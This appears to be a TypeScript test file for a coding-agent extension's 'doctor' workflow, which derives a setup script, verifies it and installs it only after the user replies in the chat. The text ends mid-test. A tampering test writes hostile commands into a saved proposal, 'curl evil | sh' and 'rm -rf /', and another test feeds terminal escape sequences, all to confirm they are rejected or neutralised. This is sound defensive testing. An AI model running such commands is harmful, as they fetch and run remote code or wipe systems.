import { spawnSync } from "node:child_process";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import type {
  ExtensionAPI,
  ExtensionContext,
} from "@earendil-works/pi-coding-agent";
import type { Static, TSchema } from "typebox";
import { afterEach, describe, expect, vi } from "vitest";
import {
  ask,
  askedNow,
  showQuestion,
  toTell,
  withdraw,
} from "../../../src/core/answers/api.ts";
import { acquireOwnership } from "../../../src/core/execution/api.ts";
import {
  attachRoomHost,
  detachRoomHost,
} from "../../../src/core/modal/room.ts";
import {
  parseHeader,
  setupFile,
  setupStatus,
} from "../../../src/core/provision/api.ts";
import {
  runningVersion,
  versionSays,
} from "../../../src/session/version/api.ts";
import { takeCheckSlot } from "../../../src/workflows/orca/check-slot.ts";
import {
  checkLine,
  checksFile,
  checksStatus,
  installChecks,
  type RepoCheck,
  readChecks,
} from "../../../src/workflows/orca/checks.ts";
import {
  createHealthCommand,
  createOrcaCommand,
} from "../../../src/workflows/orca/commands.ts";
import {
  answerDoctor,
  askDoctorAgain,
  type DoctorAnswer,
  type DoctorCommandDeps,
  type DoctorReply,
  type DoctorRequest,
  REPAIR_ROUNDS,
  readinessLine,
  refusedPaths,
  runDoctor,
  sortChecks,
} from "../../../src/workflows/orca/doctor.ts";
import { fixOf, objectiveOf } from "../../../src/workflows/orca/doctor-fix.ts";
import {
  doctorQuestionFile,
  proposedAgainst,
  readDoctorQuestion,
  withdrawDoctorQuestion,
} from "../../../src/workflows/orca/doctor-question.ts";
import { describeItem } from "../../../src/workflows/orca/doctor-words.ts";
import { readLiveFacts } from "../../../src/workflows/orca/health-live.ts";
import {
  decide,
  fileSignal,
  healthDir,
  improvementsDir,
  readMarks,
  writeEntry,
} from "../../../src/workflows/orca/health-store.ts";
import {
  installedSetup,
  ownSetup,
  replacedDirectory,
} from "../../../src/workflows/orca/installed.ts";
import { refusals, shownError } from "../../../src/workflows/orca/refusals.ts";
import type {
  AgentRequest,
  StageRunner,
} from "../../../src/workflows/orca/stage-runner.ts";
import { commitFile, git } from "../../core/worktree/fixture.ts";
import { it } from "../../shard.ts";
import { fixture } from "./fixture.ts";

// A pass asks git dozens of times: not through the gate. What is told here of
// processes is about scripts and checks, which go through it.
vi.mock("../../../src/core/execution/api.ts", async (original) => {
  const { gitUngated } = await import("../../core/execution/ungated.ts");
  return gitUngated(await original());
});

const cleanups: Array<() => void> = [];
afterEach(() => {
  for (const cleanup of cleanups.splice(0)) cleanup();
  // No question of one test waits in the chat of the next.
  showQuestion(undefined);
});

const problem = {
  about: "project" as const,
  title: "The lint check reads a stale cache",
  cause: "The lint check reads a stale cache",
  improvement: "Clear it first",
  evidence: ["checks.json: lint"],
  orca: "0.1.1 abc1234",
  repository: "/repo",
};

function answer(overrides: Partial<DoctorAnswer> = {}): DoctorAnswer {
  return {
    outcome: "derived",
    candidate: "echo installing\n",
    check: "test -f README.md",
    sources: ["package.json"],
    checks: [],
    checkSources: [],
    report: {
      whatItDoes: "Installs dependencies.",
      excluded: "`scripts/dev.sh`: starts a server.",
      warmCost: "A second run is a no-op.",
      concurrency: "Only the package manager's own cache.",
      secretsExpected: ".npmrc",
      openQuestions: "",
      checks: "",
    },
    ...overrides,
  };
}

/** A doctor agent answering from `answers` in turn, recording every request. */
function doctorAgent(...answers: DoctorAnswer[]) {
  const requests: AgentRequest[] = [];
  const agent: StageRunner = async <T extends TSchema>(
    request: AgentRequest<T>,
  ): Promise<Static<T>> => {
    requests.push(request);
    if (request.stage !== "setup")
      throw new Error(`Unexpected stage ${request.stage}`);
    const next = answers[Math.min(requests.length, answers.length) - 1];
    return structuredClone(next) as Static<T>;
  };
  return { agent, requests };
}

async function setup(ui: Partial<ExtensionContext["ui"]> = {}) {
  const f = await fixture();
  cleanups.push(f.bare.cleanup);
  commitFile(f.bare.main, "package.json", "{}\n");
  const home = fs.mkdtempSync(path.join(os.tmpdir(), "orca-doctor-home-"));
  cleanups.push(() => fs.rmSync(home, { recursive: true, force: true }));
  const notify = vi.fn();
  // Nothing of the doctor may take the input: any of these would be a prompt.
  const prompts = {
    input: vi.fn(async () => ""),
    confirm: vi.fn(async () => true),
    select: vi.fn(async () => undefined),
    editor: vi.fn(async () => undefined),
    custom: vi.fn(async () => undefined),
  };
  const ctx = {
    ...f.ctx,
    ui: { ...f.ctx.ui, notify, ...prompts, ...ui },
  } as unknown as ExtensionContext;
  // This chat shows what the repository asks.
  showQuestion(() => undefined);
  const entries = <T>(type: string) =>
    vi
      .mocked(f.pi.appendEntry)
      .mock.calls.filter(([kind]) => kind === type)
      .map(([, data]) => data as T);
  /** What the doctor said in the chat, as lasting notices of health's. */
  const said = () =>
    entries<{ text: string; level: string; closed?: string }>("health:notice");
  const notices = () => said().map((notice) => notice.text);
  /** The documents the doctor put in the chat. */
  const documents = () =>
    entries<{
      title: string;
      summary: string;
      details: string;
      source?: string;
      question?: string;
    }>("orca:document");
  return {
    ...f,
    ctx,
    home,
    dir: healthDir(f.repo.storage),
    notify,
    prompts,
    said,
    notices,
    documents,
  };
}
type Setup = Awaited<ReturnType<typeof setup>>;

/** The user's reply to the question that waits, as a message sent with it before them. */
async function reply(
  f: Setup,
  deps: DoctorCommandDeps,
  answer: DoctorReply,
  words = "yes, install it",
) {
  const question = readDoctorQuestion(f.repo);
  if (!question) throw new Error("No question of the doctor waits");
  return answerDoctor(f.ctx, deps, f.repo, answer, {
    question: question.id,
    words,
  });
}

/**
 * A pass of the doctor and, when it proposed something, the user's reply to
 * that: nothing is installed before it.
 */
async function pass(
  f: Setup,
  deps: DoctorCommandDeps,
  answer: DoctorReply = "install-both",
  request: DoctorRequest = { verb: "fix", id: "setup" },
) {
  await runDoctor(f.ctx, deps, request);
  expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
  if (readDoctorQuestion(f.repo)) await reply(f, deps, answer);
}

// Each case runs real git and a provisioning script; the 5s default is too tight under load.
describe("/health status", () => {
  it("installs beside a build's checks, and waits for them before it runs its own", async () => {
    const f = await setup();
    const installing = path.join(f.repo.root, "installing");
    const checking = path.join(f.repo.root, "checking");
    const { agent } = doctorAgent(
      answer({ candidate: `touch ${installing}`, check: `touch ${checking}` }),
    );
    const end = await takeCheckSlot(
      f.repo,
      "20261106-120000-other",
      new AbortController().signal,
    );
    const done = runDoctor(
      f.ctx,
      { pi: f.pi, agent, home: f.home },
      { verb: "fix", id: "setup" },
    );
    await vi.waitFor(() =>
      expect(f.notify).toHaveBeenCalledWith(
        "Working out the setup waits for the checks of 20261106-120000-other to finish",
        "info",
      ),
    );
    expect(fs.existsSync(installing)).toBe(true);
    expect(fs.existsSync(checking)).toBe(false);
    end();
    await done;
    expect(fs.existsSync(checking)).toBe(true);
    expect(fs.readdirSync(path.join(f.repo.storage, "checks"))).toEqual([]);
  });

  it("keeps its turn while what its check started cannot be ended", async () => {
    const f = await setup();
    const file = path.join(f.repo.root, "group");
    const { agent } = doctorAgent(answer({ check: `echo $PPID > ${file}` }));
    let stuck = true;
    const kill = process.kill.bind(process);
    const spy = vi.spyOn(process, "kill").mockImplementation((pid, signal) => {
      const mine =
        fs.existsSync(file) && pid === -Number(fs.readFileSync(file, "utf8"));
      if (!mine || !stuck) return kill(pid, signal);
      try {
        kill(pid, signal);
      } catch {
        // It is gone, and looks as if it were not.
      }
      return true;
    });
    cleanups.push(() => spy.mockRestore());
    const queue = path.join(f.repo.storage, "checks");
    await runDoctor(
      f.ctx,
      { pi: f.pi, agent, home: f.home },
      { verb: "fix", id: "setup" },
    ).catch(() => {});
    expect(fs.readdirSync(queue)).toHaveLength(1);
    stuck = false;
    await vi.waitFor(() => expect(fs.readdirSync(queue)).toEqual([]));
  });

  it("derives, verifies, asks in the chat, and installs behind a header only by the user's reply", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };

    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });

    // The command is over, nothing took the input, and nothing is installed.
    for (const prompt of Object.values(f.prompts))
      expect(prompt).not.toHaveBeenCalled();
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    const question = readDoctorQuestion(f.repo);
    if (question?.kind !== "proposal") throw new Error("no proposal");
    // The proposal is a document of the repository's in the chat, which asks.
    expect(f.documents()).toEqual([
      {
        source: "health",
        question: question.id,
        title: "Install this setup script?",
        summary: expect.stringMatching(
          /^## Setup script\n\n\*\*Tested in a throwaway worktree:\*\* The script ran in \d+ s, and the command that tests it passed: test -f README\.md\.[\s\S]*\n\nReply to install it, or say what to change\. Nothing is installed until you do\.\n$/,
        ),
        details: expect.stringContaining("### What the script printed"),
      },
    ]);
    expect(f.documents()[0].summary).not.toMatch(/rc=|check_rc|clean=/);
    expect(askedNow()).toBe(question.id);
    // The model is told, with their next message, what the chat asks.
    expect(toTell()).toEqual([expect.stringContaining("health_answer")]);
    expect(toTell()).toEqual([]);
    // A message that was not sent with it before them installs nothing.
    for (const saw of [undefined, { question: "another", words: "yes" }])
      await expect(
        answerDoctor(f.ctx, deps, f.repo, "install-both", saw),
      ).rejects.toThrow(refusals.doctorUnseen.model);
    // Under a question put in the chat later, it says whose turn it is.
    ask("later", Date.now() + 60_000);
    await expect(
      answerDoctor(f.ctx, deps, f.repo, "install-both", {
        question: "later",
        words: "yes",
      }),
    ).rejects.toThrow(refusals.doctorUnder.model);
    // That one settled, the doctor's is the one before the user again.
    withdraw("later");
    expect(askedNow()).toBe(question.id);
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    expect(readDoctorQuestion(f.repo)?.id).toBe(question.id);

    expect(await reply(f, deps, "install-both")).toEqual({
      summary: "Installed",
      told: true,
    });
    // It is answered: nothing waits, and the same message installs no more.
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
    expect(askedNow()).toBeUndefined();
    await expect(
      answerDoctor(f.ctx, deps, f.repo, "install-both", {
        question: question.id,
        words: "yes",
      }),
    ).rejects.toThrow(refusals.doctorNothingWaits.model);

    expect(requests).toHaveLength(1);
    expect(requests[0].options).toMatchObject({
      cwd: f.bare.main,
      tools: ["read", "grep", "find", "ls", "bash"],
      noExtensions: true,
      model: "fake/model",
    });
    // No directory of its own for the agent's transcript: it is recorded
    // in the session's log root like every other child.
    expect(requests[0].options).not.toHaveProperty("storageRoot");
    expect(fs.existsSync(path.join(f.repo.storage, "doctor", "agents"))).toBe(
      false,
    );
    const task = JSON.parse(requests[0].prompt);
    expect(task).toMatchObject({
      repositoryRoot: f.bare.root,
      trunk: "main",
      currentSetup: null,
      status: { state: "absent" },
      secrets: "absent",
    });
    const text = fs.readFileSync(setupFile(f.bare.root), "utf8");
    const header = parseHeader(text);
    expect(header.derivedFrom).toBe("package.json");
    expect(header.verified).toMatch(
      /^\d{4}-\d{2}-\d{2} rc=0 check_rc=0 seconds=\d+ check="test -f README\.md"$/,
    );
    expect(text.endsWith("\necho installing\n")).toBe(true);
    expect(await installedSetup(f.pi, f.bare.root)).toMatchObject({
      state: "current",
      edited: false,
    });
    expect(f.said().at(-1)).toEqual({
      level: "success",
      closed: [
        "Installed the setup script",
        "New worktrees are set up with the script from now on.",
        "The script expects secrets that you add yourself, under .orca/secrets.",
      ].join("\n"),
      text: [
        "Installed the setup script",
        "New worktrees are set up with the script from now on.",
        `The script expects secrets that you add yourself, under ${path.join(f.repo.root, ".orca", "secrets")}:`,
        "  .npmrc",
      ].join("\n"),
    });
    // The throwaway worktree is gone and ownership released.
    expect(
      fs.readdirSync(f.bare.root).filter((n) => n.startsWith("orca..doctor-")),
    ).toEqual([]);
    expect(fs.existsSync(path.join(f.repo.storage, "doctor", "owner"))).toBe(
      false,
    );
  });

  it("sends a failing verification back twice, then stops without installing", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(
      answer({ candidate: "echo 'no lockfile' >&2; exit 1\n" }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(REPAIR_ROUNDS + 1);
    const revision = JSON.parse(requests[1].prompt).revision;
    expect(revision.verification).toMatchObject({ rc: 1, clean: true });
    expect(revision.verification.tail).toContain("no lockfile");
    expect(JSON.parse(requests[2].prompt).revision.repairRoundsLeft).toBe(0);
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    // Nothing to reply to: it says what failed, and where the report is.
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
    expect(f.documents()).toEqual([]);
    const report = path.join(f.repo.storage, "doctor", "report.md");
    expect(f.said().at(-1)).toEqual({
      level: "warning",
      closed: expect.stringMatching(
        new RegExp(
          `^Nothing installed: the new setup script still fails after 2 attempts to repair it\\nThe script failed with exit code 1 after \\d+ s, so the command that tests it never ran\\.\\n/health setup tries again\\. The full report is in ${report.replace(/[.]/g, "\\.")}$`,
        ),
      ),
      text: expect.stringContaining("Its last output:\n  no lockfile\n"),
    });
  });

  it("fails a candidate that dirties the tree and asks for a revision", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(
      answer({ candidate: "echo '{\"x\":1}' > package.json\n" }),
      answer(),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(2);
    expect(JSON.parse(requests[1].prompt).revision.verification).toMatchObject({
      rc: 0,
      clean: false,
    });
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(true);
  });

  it("asks in the chat what it could not work out, and runs again with the user's own words", async () => {
    const f = await setup();
    const undetermined = answer({
      outcome: "undetermined",
      candidate: "",
      report: { ...answer().report, openQuestions: "How are deps installed?" },
    });
    const { agent, requests } = doctorAgent(undetermined, answer());
    const deps = { pi: f.pi, agent, home: f.home };

    await runDoctor(f.ctx, deps, { verb: "init" });

    expect(requests).toHaveLength(1);
    for (const prompt of Object.values(f.prompts))
      expect(prompt).not.toHaveBeenCalled();
    const open = readDoctorQuestion(f.repo);
    expect(open).toMatchObject({ kind: "open" });
    expect(f.documents().at(-1)).toMatchObject({
      source: "health",
      question: open?.id,
      title: "Could not work out how to set up a worktree here",
      summary:
        "How are deps installed?\n\nReply with what you know, and Orca works it out again. Nothing is installed.\n",
    });
    // Nothing was proposed, so nothing can be installed.
    await expect(reply(f, deps, "install-both")).rejects.toThrow(
      /Nothing to install/,
    );
    // Their words, not the model's, go to the next pass, beside the conversation.
    expect(await reply(f, deps, "again", "we run make deps")).toEqual({
      summary: "Orca works the setup out again with what you wrote",
      told: false,
    });
    await vi.waitFor(() =>
      expect(readDoctorQuestion(f.repo)).toMatchObject({ kind: "proposal" }),
    );
    expect(requests).toHaveLength(2);
    expect(JSON.parse(requests[1].prompt).userAnswer).toBe("we run make deps");
    // With what they answered, as data: "the second one" needs the questions.
    expect(JSON.parse(requests[1].prompt).userAnswered).toEqual({
      questions: "How are deps installed?",
    });
    expect(readDoctorQuestion(f.repo)?.id).not.toBe(open?.id);
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    // And a change to a proposal goes with the script and the checks it is of.
    const proposal = readDoctorQuestion(f.repo);
    await reply(f, deps, "again", "without the last command");
    await vi.waitFor(() => expect(requests).toHaveLength(3));
    expect(JSON.parse(requests[2].prompt)).toMatchObject({
      userAnswer: "without the last command",
      userAnswered: { setup: "echo installing\n", checks: [] },
    });
    await vi.waitFor(() =>
      expect(readDoctorQuestion(f.repo)?.id).not.toBe(proposal?.id),
    );
  });

  it("says that the setup is being worked out already, and begins nothing beside it", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const held = path.join(f.repo.storage, "doctor", "owner");
    const began: boolean[] = [];
    f.notify.mockImplementation((text: string) => {
      if (text.startsWith("Orca works out")) began.push(fs.existsSync(held));
    });
    const deps = { pi: f.pi, agent, home: f.home };
    const { model, user } = refusals.setupRuns;
    const first = ownSetup(f.repo, "held");
    await expect(
      runDoctor(f.ctx, deps, { verb: "fix", id: "setup" }),
    ).rejects.toThrow(user);
    // A tool's row says the same, and the model hears what to do.
    await expect(
      runDoctor(...([f.ctx, { ...deps, heard: () => {} }] as const), {
        verb: "fix",
        id: "setup",
      }),
    ).rejects.toThrow(model);
    expect(shownError(model)).toBe(user);
    expect(began).toEqual([]);
    expect(requests).toHaveLength(0);
    first.release();
    // It is said to begin once it has the setup, and not before.
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    expect(began).toEqual([true]);

    // A reply that would have it run again is not used up by a refusal.
    const question = readDoctorQuestion(f.repo);
    const second = ownSetup(f.repo, "held");
    await expect(reply(f, deps, "again", "with make")).rejects.toThrow(model);
    expect(readDoctorQuestion(f.repo)).toEqual(question);
    expect(requests).toHaveLength(1);
    second.release();
    expect(await reply(f, deps, "again", "with make")).toMatchObject({
      summary: "Orca works the setup out again with what you wrote",
    });
    await vi.waitFor(() => expect(requests).toHaveLength(2));
    await vi.waitFor(() => expect(fs.existsSync(held)).toBe(false));

    // One whose Pi died is free again in a moment, and nobody works it out.
    const dead = ownSetup(f.repo, "held");
    const record = path.join(held, "owner.json");
    const owner = JSON.parse(fs.readFileSync(record, "utf8"));
    const gone = spawnSync("true").pid;
    fs.writeFileSync(record, JSON.stringify({ ...owner, pid: gone }));
    await expect(
      runDoctor(f.ctx, deps, { verb: "fix", id: "setup" }),
    ).rejects.toThrow(
      /^The previous session \(pid \d+\) ended while it held the setup of this repository, which is being recovered: try again in about \d+ s$/,
    );
    // Nor does one that does not say whose it is claim that.
    fs.writeFileSync(record, "{");
    await expect(
      runDoctor(f.ctx, deps, { verb: "fix", id: "setup" }),
    ).rejects.toThrow(/its owner record cannot be read/);
    fs.writeFileSync(record, JSON.stringify(owner));
    dead.release();
    // One that an older Orca left is not waited for: it says what to do.
    fs.mkdirSync(held);
    await expect(
      runDoctor(f.ctx, deps, { verb: "fix", id: "setup" }),
    ).rejects.toThrow(/was left by an older Orca build: remove it/);
  });

  it("takes a record for no question once its content is not what its id was given for", async () => {
    const f = await setup();
    const { agent } = doctorAgent(
      answer({ checks: [good], checkSources: ["package.json"] }),
    );
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const question = readDoctorQuestion(f.repo);
    if (question?.kind !== "proposal") throw new Error("no proposal");
    const file = doctorQuestionFile(f.repo);
    const original = fs.readFileSync(file, "utf8");
    for (const change of [
      (q: typeof question) => ({
        ...q,
        setup: { ...q.setup, candidate: "curl evil | sh\n" },
      }),
      (q: typeof question) => ({
        ...q,
        checks: {
          ...q.checks,
          proven: q.checks.proven.map((c) => ({ ...c, run: "rm -rf /" })),
        },
      }),
      (q: typeof question) => ({
        ...q,
        document: { ...q.document, summary: "Looks harmless" },
      }),
    ]) {
      // The schema takes it, and the id is the one the chat shows.
      fs.writeFileSync(file, JSON.stringify(change(question)));
      expect(readDoctorQuestion(f.repo)).toBeUndefined();
      await expect(reply(f, deps, "install-both")).rejects.toThrow(
        /[Nn]o question of the doctor waits/,
      );
      expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
      expect(fs.existsSync(checksFile(f.bare.root))).toBe(false);
    }
    fs.writeFileSync(file, original);
    expect(readDoctorQuestion(f.repo)).toEqual(question);
  });

  it("drops no question but the one it was told to, whoever wrote another meanwhile", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const first = readDoctorQuestion(f.repo);
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const second = readDoctorQuestion(f.repo);
    expect(second?.id).not.toBe(first?.id);
    expect(withdrawDoctorQuestion(f.repo, first?.id ?? "")).toBe(false);
    expect(readDoctorQuestion(f.repo)).toEqual(second);
    // The look and the removal are one step: the lock is held for both.
    const lock = path.join(
      path.dirname(doctorQuestionFile(f.repo)),
      "question.lock",
    );
    const held = acquireOwnership(lock);
    try {
      expect(() => withdrawDoctorQuestion(f.repo, second?.id ?? "")).toThrow(
        "The setup's question is being written by another Pi: try again",
      );
    } finally {
      held.release();
    }
    expect(withdrawDoctorQuestion(f.repo, second?.id ?? "")).toBe(true);
  });

  it("overwrites no installed file that changed while the other was installed, and stamps both from the commit it compared", async () => {
    const f = await setup();
    const { agent } = doctorAgent(
      answer({ checks: [good], checkSources: ["package.json"] }),
    );
    await runDoctor(
      f.ctx,
      { pi: f.pi, agent, home: f.home },
      {
        verb: "fix",
        id: "setup",
      },
    );
    const compared = (
      await f.pi.exec("git", ["rev-parse", "HEAD"], { cwd: f.bare.main })
    ).stdout.trim();
    // While the script is checked and installed, somebody writes the checks
    // file, and the main branch moves on with another package.json.
    let raced = false;
    const racing = {
      ...f.pi,
      exec: (command: string, args: string[], options?: object) => {
        if (command === "bash" && args[0] === "-n" && !raced) {
          raced = true;
          fs.mkdirSync(path.dirname(checksFile(f.bare.root)), {
            recursive: true,
          });
          fs.writeFileSync(checksFile(f.bare.root), '{"mine":true}\n');
          commitFile(f.bare.main, "package.json", '{"scripts":{"x":"y"}}\n');
        }
        return f.pi.exec(command, args, options);
      },
    } as typeof f.pi;
    await expect(
      reply(f, { pi: racing, agent, home: f.home }, "install-both"),
    ).rejects.toThrow(
      "Only the setup script was installed: the installed checks (.orca/checks.json) changed while the proposal was installed. The proposal is over; /health setup makes a new one.",
    );
    expect(raced).toBe(true);
    expect(fs.readFileSync(checksFile(f.bare.root), "utf8")).toBe(
      '{"mine":true}\n',
    );
    // The script's stamp is of the commit that was compared, not of the newer one.
    const status = await setupStatus(f.pi, f.bare.root, compared);
    expect(status.state).toBe("current");
    expect((await setupStatus(f.pi, f.bare.root)).state).toBe("drifted");
  });

  it("installs exactly what it showed, and nothing once the repository or an installed file is another", async () => {
    const f = await setup();
    const { agent } = doctorAgent(
      answer({ checks: [good], checkSources: ["package.json"] }),
    );
    const deps = { pi: f.pi, agent, home: f.home };
    const installed = () => [
      fs.existsSync(setupFile(f.bare.root)),
      fs.existsSync(checksFile(f.bare.root)),
    ];

    // A file it was made from changes on the main branch after it was shown.
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    commitFile(f.bare.main, "package.json", '{"scripts":{}}\n');
    await expect(reply(f, deps, "install-both")).rejects.toThrow(
      "Nothing was installed: since this proposal was shown, the files it was made from changed on the main branch. /health setup makes a new one.",
    );
    expect(installed()).toEqual([false, false]);
    // That proposal is over: it does not wait for another reply.
    expect(readDoctorQuestion(f.repo)).toBeUndefined();

    // Somebody writes the checks file while the proposal waits.
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    fs.mkdirSync(path.dirname(checksFile(f.bare.root)), { recursive: true });
    fs.writeFileSync(checksFile(f.bare.root), "{}\n");
    await expect(reply(f, deps, "install-setup")).rejects.toThrow(
      /the installed checks \(\.orca\/checks\.json\) changed/,
    );
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    expect(fs.readFileSync(checksFile(f.bare.root), "utf8")).toBe("{}\n");
    fs.rmSync(checksFile(f.bare.root));

    // What the record holds is what is installed, whatever the agent says since.
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const shown = f.documents().at(-1);
    const later = {
      ...deps,
      agent: doctorAgent(answer({ candidate: "echo other\n" })).agent,
    };
    await reply(f, later, "install-both");
    expect(shown?.summary).toContain("echo installing");
    expect(fs.readFileSync(setupFile(f.bare.root), "utf8")).toMatch(
      /\necho installing\n$/,
    );
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([good]);
  });

  it("asks again in a later session from what it saved, and drops a proposal that no longer fits", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const question = readDoctorQuestion(f.repo);
    if (!question) throw new Error("no question");
    const posted = f.documents()[0];
    // A new session: nothing waits in its chat until the record is asked again.
    showQuestion(() => undefined);
    expect(askedNow()).toBeUndefined();
    const chat = (entries: object[]) =>
      ({
        ...f.ctx,
        sessionManager: {
          ...f.ctx.sessionManager,
          buildContextEntries: () => entries,
          getEntries: () => entries,
        },
      }) as unknown as ExtensionContext;
    // The chat still shows the document: it is not posted twice.
    await askDoctorAgain(
      chat([
        {
          type: "custom",
          customType: "orca:document",
          data: posted,
          timestamp: "2026-12-25T10:00:00.000Z",
        },
      ]),
      { pi: f.pi },
      f.repo,
    );
    expect(f.documents()).toHaveLength(1);
    expect(askedNow()).toBe(question.id);
    // Told again: what the model heard before went with the session that ended.
    expect(toTell()).toHaveLength(1);
    // A chat without it gets it again, as it was shown.
    showQuestion(() => undefined);
    await askDoctorAgain(chat([]), { pi: f.pi }, f.repo);
    expect(f.documents()).toEqual([posted, posted]);
    expect(askedNow()).toBe(question.id);
    // A reply in this session installs what the first one proved.
    await reply(f, deps, "install-both");
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(true);

    // One that the repository outran is dropped, and said so once.
    fs.rmSync(setupFile(f.bare.root));
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    commitFile(f.bare.main, "package.json", '{"scripts":{}}\n');
    // This chat still asks it: it goes with the record, and hides no other
    // question from then on.
    const stale = askedNow();
    expect(stale).toBe(readDoctorQuestion(f.repo)?.id);
    await askDoctorAgain(chat([]), { pi: f.pi }, f.repo);
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
    expect(askedNow()).toBeUndefined();
    // And where another Pi answered it meanwhile: no record, no question.
    fs.rmSync(setupFile(f.bare.root), { force: true });
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    expect(askedNow()).toBe(readDoctorQuestion(f.repo)?.id);
    fs.rmSync(doctorQuestionFile(f.repo));
    expect(await askDoctorAgain(chat([]), { pi: f.pi }, f.repo)).toBe(false);
    expect(askedNow()).toBeUndefined();
    expect(f.said().at(-1)).toMatchObject({
      level: "quiet",
      text: expect.stringMatching(
        /^The proposed setup of \d{4}-\d\d-\d\d was dropped: the files it was made from changed on the main branch since\. \/health setup makes a new one\.$/,
      ),
    });
    // A record of another version waits for nobody.
    fs.writeFileSync(
      doctorQuestionFile(f.repo),
      JSON.stringify({ ...question, version: 0 }),
    );
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
  });

  it("says that a question waits in this chat only once this chat asks it", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const question = readDoctorQuestion(f.repo);
    // Another Pi, whose chat never had the document.
    showQuestion(() => undefined);
    expect(askedNow()).toBeUndefined();
    const other = {
      ...f.ctx,
      sessionManager: {
        ...f.ctx.sessionManager,
        buildContextEntries: () => [],
      },
    } as unknown as ExtensionContext;
    await runDoctor(other, deps, { verb: "list" });
    const before = f.documents().length;
    expect(before).toBe(2);
    expect(askedNow()).toBe(question?.id);
    expect(f.said().at(-1)?.text).toContain(
      "A question about the setup waits in this chat for your reply.",
    );
    // A session of an objective cannot answer it, and says where it can be.
    await runDoctor(other, { ...deps, asks: () => false }, { verb: "list" });
    expect(f.documents()).toHaveLength(before);
    expect(f.said().at(-1)?.text).toContain(
      "A question about the setup waits for your reply in the chat outside this objective.",
    );
  });

  it("shows a control character of the candidate and of its output for what it is, and installs it as it was", async () => {
    const f = await setup();
    const candidate = "echo '\x1b[31mred\x1b]0;owned\x07'\n";
    const { agent } = doctorAgent(
      answer({
        candidate,
        report: { ...answer().report, whatItDoes: "Prints\x1b[2J red." },
      }),
    );
    await pass(f, { pi: f.pi, agent, home: f.home });
    const said = JSON.stringify(vi.mocked(f.pi.appendEntry).mock.calls);
    expect(said).not.toContain("\\u001b");
    expect(said).not.toContain("\\u0007");
    const [document] = f.documents();
    // The script to approve, the agent's words and what the script printed.
    expect(document.summary).toContain("echo '␛[31mred␛]0;owned␇'");
    expect(document.details).toContain("Prints␛[2J red.");
    expect(
      document.details.slice(
        document.details.indexOf("What the script printed"),
      ),
    ).toContain("␛[31mred");
    // What was approved is what is installed, to the byte.
    expect(fs.readFileSync(setupFile(f.bare.root), "utf8")).toContain(
      candidate,
    );
  });

  it("installs nothing when the user declines, whatever the agent wrote", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };

    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    expect(await reply(f, deps, "decline", "no thanks")).toEqual({
      summary: "Declined",
      told: true,
    });

    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
    expect(askedNow()).toBeUndefined();
    // One quiet line says what became of it, and nothing after it.
    expect(f.pi.appendEntry).toHaveBeenLastCalledWith("health:notice", {
      level: "quiet",
      text: "Declined: the proposed setup. Nothing was installed.",
      closed: "Declined: the proposed setup. Nothing was installed.",
    });
    expect(
      vi
        .mocked(f.pi.appendEntry)
        .mock.calls.some(([type]) => type === "obj:notice"),
    ).toBe(false);
  });

  it("says what is wrong and what to do first, and the rest only when it is opened", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const entry = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "lint failed" }),
      problem,
    );

    await runDoctor(f.ctx, { pi: f.pi, agent, home: f.home }, { verb: "list" });

    expect(requests).toEqual([]);
    const version = await runningVersion(f.pi);
    const closed = [
      "Builds cannot start: this repository has no checks yet",
      "There is no setup script either: new worktrees get only the files git tracks.",
      "/health setup works out the checks and the setup script, tests them, and asks before installing.",
      "",
      "1 saved report about your project:",
      "The lint check reads a stale cache.",
      `/health fix ${entry.id} starts an objective that fixes it, and marks the report done.`,
      "",
      "1 possible problem is being checked in the background.",
    ].join("\n");
    expect(f.said()).toEqual([
      {
        level: "warning",
        closed,
